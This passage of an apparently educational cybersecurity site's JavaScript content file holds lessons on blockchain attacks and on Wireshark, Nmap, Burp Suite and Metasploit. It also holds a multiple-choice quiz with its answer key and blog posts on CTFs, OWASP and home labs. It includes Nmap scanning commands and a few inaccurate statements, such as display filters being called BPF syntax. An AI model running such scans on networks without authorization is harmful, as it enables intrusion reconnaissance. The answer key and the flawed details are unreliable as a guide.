- Larger networks (like Bitcoin) are extremely expensive to attack
- Checkpointing in smaller networks
- Switching to Proof-of-Stake (which has different attack economics)
- Increasing confirmation requirements for large transactions`,
        keyPoints: [
          "51% attack allows double spending and transaction blocking",
          "Cannot create new coins or steal from arbitrary wallets",
          "Smaller networks are more vulnerable due to lower attack costs",
          "Bitcoin's massive hash rate makes a 51% attack economically infeasible"
        ]
      },
      {
        id: "double-spending",
        title: "Double Spending",
        description: "The risk of spending the same digital currency more than once.",
        content: `Double spending is a potential flaw in digital currency systems where the same digital token can be spent more than once. This is a fundamental problem that blockchain technology solves.

**How Blockchain Prevents Double Spending:**
1. **Transaction Confirmation**: Transactions are broadcast to the network and included in a block
2. **Block Confirmation**: Once a block is mined, the transaction is "confirmed"
3. **Consensus**: Network nodes agree on the order of transactions
4. **Longest Chain Rule**: The longest chain of blocks is considered the valid one
5. **Reversing Requires Majority**: To double spend, an attacker must control the majority of hash power

**Types of Double Spending:**
- **Race Attack**: Send two conflicting transactions simultaneously to different nodes
- **Finney Attack**: Miner pre-mines a block with a transaction, then broadcasts a conflicting transaction
- **Vector76 Attack**: Combination of race and Finney attack
- **51% Attack**: Reorganize the blockchain to reverse confirmed transactions

**Prevention in Practice:**
- **Wait for Confirmations**: Merchants should wait for 6+ confirmations for large transactions
- **Use Payment Processors**: Services that handle risk and provide instant confirmations
- **Monitor for Conflicts**: Detect conflicting transactions before confirming payment
- **Trusted Nodes**: Some systems use trusted nodes for instant verification
- **Lightning Network**: Off-chain transactions settle on the main chain later`,
        keyPoints: [
          "Double spending is the risk of using the same digital currency twice",
          "Blockchain prevents double spending through consensus and confirmation",
          "Waiting for multiple confirmations reduces double spending risk",
          "51% attacks are the only way to double spend confirmed transactions"
        ]
      },
      {
        id: "consensus",
        title: "Consensus Mechanisms",
        description: "Protocols that ensure agreement among distributed nodes on blockchain state.",
        content: `A consensus mechanism is a protocol used in blockchain networks to achieve agreement on a single data value or state among distributed processes or systems. It ensures all nodes in the network agree on the validity of transactions.

**Proof of Work (PoW):**
- Miners compete to solve computational puzzles
- First to solve gets to add the next block and earn rewards
- Used by: Bitcoin, Ethereum (pre-merge), Litecoin
- Pros: Proven security, true decentralization
- Cons: High energy consumption, slow transaction speed, expensive hardware

**Proof of Stake (PoS):**
- Validators are chosen based on amount of cryptocurrency staked
- No energy-intensive mining; instead of computational power, economic stake secures network
- Used by: Ethereum 2.0, Cardano, Solana, Polkadot
- Pros: Energy efficient, faster, lower barrier to entry
- Cons: Potential for centralization (wealthy get wealthier)

**Other Mechanisms:**
- **Delegated Proof of Stake (DPoS)**: Token holders vote for delegates who validate transactions
- **Proof of Authority (PoA)**: Pre-approved validators, used in private/consortium chains
- **Proof of Burn (PoB)**: Destroy coins to gain mining rights
- **Byzantine Fault Tolerance (BFT)**: Used in permissioned blockchains (Hyperledger, Ripple)
- **Proof of History (PoH)**: Solana's innovation for timestamping transactions

**The Byzantine Generals Problem**: Consensus mechanisms solve this classic distributed systems problem of achieving agreement among distributed parties when some may be malicious.`,
        keyPoints: [
          "PoW uses computational work; PoS uses economic stake",
          "Ethereum transitioned from PoW to PoS to reduce energy consumption",
          "All consensus mechanisms solve the Byzantine Generals Problem",
          "PoS is generally faster and more energy-efficient than PoW"
        ]
      }
    ]
  },
  {
    id: "tools",
    title: "Security Tools",
    description: "Essential tools used by cybersecurity professionals for testing and defense.",
    icon: "Wrench",
    subtopics: [
      {
        id: "wireshark",
        title: "Wireshark",
        description: "Open-source network protocol analyzer for network troubleshooting and analysis.",
        content: `Wireshark is the world's most popular network protocol analyzer. It allows you to capture and interactively browse the traffic running on a computer network.

**Key Features:**
- **Live Packet Capture**: Capture packets from network interfaces in real-time
- **Deep Inspection**: Analyze hundreds of protocols with detailed dissection
- **Filtering**: Powerful display filters (BPF syntax) to focus on specific traffic
- **Color Coding**: Highlight different packet types for easier analysis
- **Export**: Save captures in multiple formats for further analysis
- **Cross-Platform**: Available on Windows, macOS, Linux

**Common Use Cases:**
- Network troubleshooting and diagnostics
- Security analysis (detecting malicious traffic)
- Protocol development and education
- Network performance analysis
- Forensic investigation

**Essential Filters:**
- \`ip.addr == 192.168.1.1\` - Filter by IP address
- \`tcp.port == 80\` - Filter by TCP port
- \`http\` - Show only HTTP traffic
- \`dns\` - Show only DNS traffic
- \`ssl.handshake\` - Show SSL/TLS handshake

**Ethical Considerations:**
- Only capture traffic on networks you own or have explicit permission to monitor
- Capturing traffic on public networks without authorization may be illegal
- Always follow responsible disclosure when finding vulnerabilities`,
        keyPoints: [
          "Wireshark is the most popular network protocol analyzer",
          "Can capture and analyze hundreds of network protocols",
          "Display filters help focus on specific traffic patterns",
          "Only use on networks you own or have permission to monitor"
        ]
      },
      {
        id: "nmap",
        title: "Nmap",
        description: "Network discovery and security auditing tool.",
        content: `Nmap (Network Mapper) is a free and open-source utility for network discovery and security auditing. It is used to discover hosts and services on a computer network by sending packets and analyzing responses.

**Key Features:**
- **Host Discovery**: Find live hosts on a network
- **Port Scanning**: Discover open ports and services
- **OS Detection**: Determine operating system of target hosts
- **Version Detection**: Identify software versions running on open ports
- **Scriptable**: Nmap Scripting Engine (NSE) for vulnerability detection
- **Flexible**: Scans single hosts or entire networks

**Common Scan Types:**
- **TCP SYN Scan (-sS)**: Fast, stealthy, default scan type
- **TCP Connect Scan (-sT)**: Completes full TCP handshake, more detectable
- **UDP Scan (-sU)**: Scans UDP ports (slower, often skipped)
- **OS Detection (-O)**: Attempts to identify target OS
- **Version Detection (-sV)**: Probes services to determine versions
- **Aggressive Scan (-A)**: Enables OS detection, version detection, script scanning, traceroute

**Basic Commands:**
- \`nmap 192.168.1.1\` - Scan single host
- \`nmap 192.168.1.0/24\` - Scan entire subnet
- \`nmap -sS -O 192.168.1.1\` - SYN scan with OS detection
- \`nmap -p 80,443,22 192.168.1.1\` - Scan specific ports
- \`nmap --script vuln 192.168.1.1\` - Run vulnerability scripts

**Important**: Only scan networks you own or have explicit written permission to test. Unauthorized scanning is illegal.`,
        codeExample: `# Basic Nmap scan examples

# Scan a single host
nmap scanme.nmap.org

# Scan a subnet for live hosts
nmap -sn 192.168.1.0/24

# Full port scan with service detection
nmap -p- -sV 192.168.1.1

# Stealth SYN scan with OS detection
nmap -sS -O 192.168.1.1

# Scan with vulnerability scripts
nmap --script vuln 192.168.1.1

# Output to file
nmap -oN results.txt 192.168.1.1`,
        keyPoints: [
          "Nmap is the standard tool for network discovery and port scanning",
          "SYN scan (-sS) is the default stealthy scan method",
          "NSE scripts can detect vulnerabilities and misconfigurations",
          "Only scan networks you own or have explicit permission to test"
        ]
      },
      {
        id: "burp-suite",
        title: "Burp Suite",
        description: "Integrated platform for web application security testing.",
        content: `Burp Suite is an integrated platform for performing security testing of web applications. It is widely used by penetration testers and security researchers to find vulnerabilities in web applications.

**Key Components:**
- **Proxy**: Intercept and modify HTTP/HTTPS requests and responses
- **Scanner**: Automated vulnerability scanning (Pro version)
- **Intruder**: Automated customized attacks (fuzzing, brute force)
- **Repeater**: Manually modify and resend individual requests
- **Sequencer**: Analyze randomness of session tokens
- **Decoder**: Encode and decode data (URL, Base64, HTML, etc.)
- **Comparer**: Compare two pieces of data to find differences

**Proxy Workflow:**
1. Configure browser to use Burp as proxy
2. Intercept requests in Burp Proxy
3. Modify, drop, or forward requests
4. Analyze responses for vulnerabilities
5. Send interesting requests to Repeater for manual testing

**Common Use Cases:**
- Finding SQL injection vulnerabilities
- Testing for XSS and CSRF
- Analyzing authentication mechanisms
- Session management testing
- API security testing
- Fuzzing inputs for unexpected behavior

**Versions:**
- **Community Edition**: Free, limited features (manual testing only)
- **Professional**: Paid, includes automated scanner, advanced features
- **Enterprise**: Paid, scalable for large organizations

**Ethical Use**: Only test web applications you own or have explicit permission to test.`,
        keyPoints: [
          "Burp Suite is the industry standard for web application security testing",
          "The proxy is the core feature for intercepting and modifying HTTP traffic",
          "Scanner automates vulnerability detection (Pro version)",
          "Only test applications you own or have explicit permission to test"
        ]
      },
      {
        id: "metasploit",
        title: "Metasploit (Educational Overview)",
        description: "Framework for developing and executing exploit code against remote targets.",
        content: `Metasploit is a penetration testing framework that provides information about security vulnerabilities and aids in penetration testing and IDS signature development. It is an essential tool for ethical hackers and security professionals.

**Architecture:**
- **msfconsole**: Interactive command-line interface
- **Modules**: Exploits, payloads, auxiliary modules, post-exploitation modules, encoders, NOPs
- **Exploits**: Code that takes advantage of a vulnerability
- **Payloads**: Code that runs after successful exploitation (e.g., reverse shell)
- **Listeners**: Wait for incoming connections from exploited targets

**Common Workflow:**
1. **Reconnaissance**: Gather information about the target
2. **Scanning**: Use Nmap or other tools to find vulnerabilities
3. **Exploitation**: Use Metasploit to attempt exploitation
4. **Post-Exploitation**: Gather information, pivot to other systems
5. **Reporting**: Document findings and remediation steps

**Ethical and Legal Framework:**
- **ONLY use in authorized environments** (labs, CTFs, authorized penetration tests)
- **NEVER** use against systems you do not own or have explicit written permission to test
- Unauthorized use is illegal under computer fraud and abuse laws in most jurisdictions
- Always obtain proper authorization and define scope before testing

**Educational Value:**
- Understanding how vulnerabilities are exploited
- Learning about post-exploitation techniques
- Understanding the importance of patching and defense in depth
- Developing IDS/IPS signatures based on exploit behavior

**Alternative for Learning**: Use Metasploitable (intentionally vulnerable VM) or Hack The Box for safe practice.`,
        keyPoints: [
          "Metasploit is a framework for penetration testing and security research",
          "Only use in authorized environments and labs",
          "Understanding exploits helps build better defenses",
          "Practice safely with Metasploitable VMs or Hack The Box"
        ]
      }
    ]
  }
];

export const quizQuestions = [
  {
    id: 1,
    question: "What is the primary purpose of cryptography?",
    options: [
      "To make data unreadable for everyone",
      "To secure communication and protect data confidentiality",
      "To slow down computer systems",
      "To create complex mathematical problems"
    ],
    correctAnswer: 1,
    category: "cryptography"
  },
  {
    id: 2,
    question: "In RSA, which key is used for encryption?",
    options: [
      "Private key",
      "Public key",
      "Both keys",
      "Neither key"
    ],
    correctAnswer: 1,
    category: "cryptography"
  },
  {
    id: 3,
    question: "What does the Diffie-Hellman key exchange allow?",
    options: [
      "Sending encrypted passwords directly",
      "Agreeing on a shared secret over public channels",
      "Breaking existing encryption",
      "Creating digital signatures"
    ],
    correctAnswer: 1,
    category: "cryptography"
  },
  {
    id: 4,
    question: "Which is the most secure approach for password hashing?",
    options: [
      "MD5",
      "SHA-1",
      "bcrypt with a salt",
      "Base64 encoding"
    ],
    correctAnswer: 2,
    category: "cryptography"
  },
  {
    id: 5,
    question: "What is the main difference between symmetric and asymmetric encryption?",
    options: [
      "Symmetric is always faster",
      "Symmetric uses one key; asymmetric uses a key pair",
      "Asymmetric is older technology",
      "Symmetric is more secure"
    ],
    correctAnswer: 1,
    category: "cryptography"
  },
  {
    id: 6,
    question: "Which layer of the OSI model does TLS operate at?",
    options: [
      "Layer 3 (Network)",
      "Layer 4 (Transport)",
      "Layer 5 (Session)",
      "Layer 7 (Application)"
    ],
    correctAnswer: 1,
    category: "network-security"
  },
  {
    id: 7,
    question: "What is the primary function of a firewall?",
    options: [
      "Detect malware",
      "Monitor and control network traffic based on security rules",
      "Encrypt all network traffic",
      "Speed up internet connections"
    ],
    correctAnswer: 1,
    category: "network-security"
  },
  {
    id: 8,
    question: "What does a VPN primarily provide?",
    options: [
      "Faster internet speeds",
      "Encrypted tunnel over public networks",
      "Free internet access",
      "Unlimited bandwidth"
    ],
    correctAnswer: 1,
    category: "network-security"
  },
  {
    id: 9,
    question: "Which is the most effective defense against SQL Injection?",
    options: [
      "Input validation only",
      "Parameterized queries (prepared statements)",
      "WAF only",
      "Using HTTPS"
    ],
    correctAnswer: 1,
    category: "cyber-attacks"
  },
  {
    id: 10,
    question: "What is XSS (Cross-Site Scripting)?",
    options: [
      "A network layer attack",
      "Injecting malicious scripts into web pages",
      "A database encryption method",
      "A type of firewall"
    ],
    correctAnswer: 1,
    category: "cyber-attacks"
  },
  {
    id: 11,
    question: "What is the primary goal of a DoS attack?",
    options: [
      "Steal user data",
      "Make services unavailable to legitimate users",
      "Install malware",
      "Encrypt files for ransom"
    ],
    correctAnswer: 1,
    category: "cyber-attacks"
  },
  {
    id: 12,
    question: "What is MFA (Multi-Factor Authentication)?",
    options: [
      "A password manager",
      "Requiring multiple verification methods to access resources",
      "A type of encryption",
      "A network monitoring tool"
    ],
    correctAnswer: 1,
    category: "authentication"
  },
  {
    id: 13,
    question: "In Kerberos, what does a TGT (Ticket Granting Ticket) do?",
    options: [
      "Encrypts all network traffic",
      "Allows requesting service tickets for specific resources",
      "Replaces the need for passwords",
      "Creates a VPN tunnel"
    ],
    correctAnswer: 1,
    category: "authentication"
  },
  {
    id: 14,
    question: "What is the main advantage of Proof of Stake over Proof of Work?",
    options: [
      "More decentralized",
      "Energy efficiency and faster transactions",
      "More secure against all attacks",
      "Easier to implement"
    ],
    correctAnswer: 1,
    category: "blockchain"
  },
  {
    id: 15,
    question: "What is a 51% attack on a blockchain?",
    options: [
      "Destroying all network nodes",
      "Gaining majority control to reverse transactions",
      "Stealing all cryptocurrency wallets",
      "Changing the maximum coin supply"
    ],
    correctAnswer: 1,
    category: "blockchain"
  }
];

export const blogPosts = [
  {
    id: 1,
    title: "Getting Started with Capture The Flag (CTF) Competitions",
    date: "2024-03-15",
    excerpt: "CTF competitions are a great way to learn cybersecurity hands-on. Here's how to get started and what resources to use.",
    content: `Capture The Flag (CTF) competitions are cybersecurity competitions where participants solve challenges to find hidden flags (strings of text). They are one of the best ways to learn practical security skills.

**Types of CTFs:**
- **Jeopardy-style**: Challenges in categories like web, crypto, forensics, reverse engineering, pwn
- **Attack-Defense**: Teams defend their own services while attacking others
- **King of the Hill**: Gain and maintain control of a system

**Popular Platforms:**
- **Hack The Box**: Realistic penetration testing labs
- **TryHackMe**: Guided learning paths for beginners
- **CTFtime**: Calendar of upcoming CTF competitions
- **PicoCTF**: Beginner-friendly by Carnegie Mellon
- **OverTheWire**: Wargames for learning Linux security

**Getting Started:**
1. Learn basic Linux command line
2. Understand networking fundamentals (TCP/IP, ports, protocols)
3. Practice with beginner challenges on TryHackMe
4. Join a CTF team or community
5. Read write-ups after competitions to learn from others

**Benefits:**
- Practical, hands-on learning
- Exposure to real-world vulnerabilities
- Networking with other security professionals
- Building a portfolio for job applications
- Often free to participate

Start with PicoCTF or TryHackMe's beginner paths. Don't get discouraged by difficult challenges — the learning curve is steep but rewarding.`,
    tags: ["CTF", "Learning", "Career"]
  },
  {
    id: 2,
    title: "Understanding the OWASP Top 10",
    date: "2024-03-22",
    excerpt: "The OWASP Top 10 is a standard awareness document for developers and web application security. Let's break down the current list.",
    content: `The OWASP Top 10 is a regularly updated report outlining the most critical security risks to web applications. It's the de facto standard for web application security awareness.

**OWASP Top 10 (2021):**

1. **Broken Access Control**: Users can act outside their intended permissions. Common issues: insecure direct object references, path traversal, missing function-level access control.

2. **Cryptographic Failures**: Previously "Sensitive Data Exposure." Weak or missing encryption, poor key management, transmitting data in plaintext.

3. **Injection**: SQL, NoSQL, OS command, and LDAP injection. User-supplied data is not validated, filtered, or sanitized.

4. **Insecure Design**: Security should be designed into applications from the start, not bolted on later.

5. **Security Misconfiguration**: Default configurations, incomplete configurations, open cloud storage, verbose error messages.

6. **Vulnerable and Outdated Components**: Using known vulnerable components, unsupported software, or unpatched systems.

7. **Identification and Authentication Failures**: Session management issues, credential stuffing, weak passwords, missing MFA.

8. **Software and Data Integrity Failures**: CI/CD pipeline vulnerabilities, insecure deserialization, missing integrity checks.

9. **Security Logging and Monitoring Failures**: Insufficient logging, poor log formats, logs not monitored, no incident response.

10. **Server-Side Request Forgery (SSRF)**: Attacker can force the server to make requests to internal resources.

**Why It Matters:**
Understanding the OWASP Top 10 helps you build more secure applications and identify vulnerabilities during code review. Many security job interviews include questions about these vulnerabilities.`,
    tags: ["Web Security", "OWASP", "Best Practices"]
  },
  {
    id: 3,
    title: "Building a Home Lab for Cybersecurity Practice",
    date: "2024-04-05",
    excerpt: "A home lab is essential for hands-on cybersecurity learning. Here's how to build one on any budget.",
    content: `A home lab is a personal environment where you can safely practice cybersecurity techniques, experiment with tools, and learn without legal or ethical risks.

**Basic Setup (Free to Low Cost):**
- **VirtualBox** or **VMware Workstation Player** (free)
- **Kali Linux**: Pre-configured penetration testing distribution
- **Metasploitable 2**: Intentionally vulnerable Linux VM
- **Windows 10/11 VM**: For testing Windows-specific attacks
- **pfSense**: Free firewall for network security practice

**Intermediate Setup:**
- Add a managed switch for VLAN practice
- Set up a dedicated router for network segmentation
- Include an IDS/IPS system (Snort, Suricata)
- Add a SIEM (Security Onion, Wazuh)

**Advanced Setup:**
- Dedicated server or NAS for VM hosting
- Cloud lab components (AWS/Azure free tiers)
- Active Directory lab for Windows domain testing
- Container environment (Docker/Kubernetes) for cloud security

**Practice Scenarios:**
- Network penetration testing
- Web application security testing
- Malware analysis (in isolated VMs)
- Forensic analysis
- Incident response simulation
- Active Directory attacks and defense

**Safety Tips:**
- Always isolate your lab from production networks
- Use snapshots to restore VMs to clean states
- Never test against systems you don't own
- Keep lab software updated for realistic practice

A home lab is an investment in your skills that pays dividends throughout your cybersecurity career.`,
    tags: ["Lab", "Practice", "Career"]
  }
];
